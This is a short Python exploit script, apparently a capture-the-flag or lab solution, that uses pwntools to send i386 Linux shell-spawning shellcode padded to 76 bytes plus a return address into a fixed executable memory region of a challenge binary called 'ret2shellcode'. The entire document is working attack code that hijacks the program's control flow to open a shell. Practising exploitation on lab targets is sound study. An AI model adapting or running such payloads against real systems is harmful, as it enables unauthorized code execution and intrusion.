#!/usr/bin/env python3
"""ret2shellcode: put shellcode in a fixed RWX mapping and return to it."""

from pwn import asm, p32, shellcraft
from common import prove, start

e, p = start("ret2shellcode")
p.recvuntil(b"input shellcode:")
shellcode = asm(shellcraft.i386.linux.sh())
assert len(shellcode) <= 64
payload = shellcode.ljust(76, b"A") + p32(0x13370000)
p.sendline(payload)
prove(p)
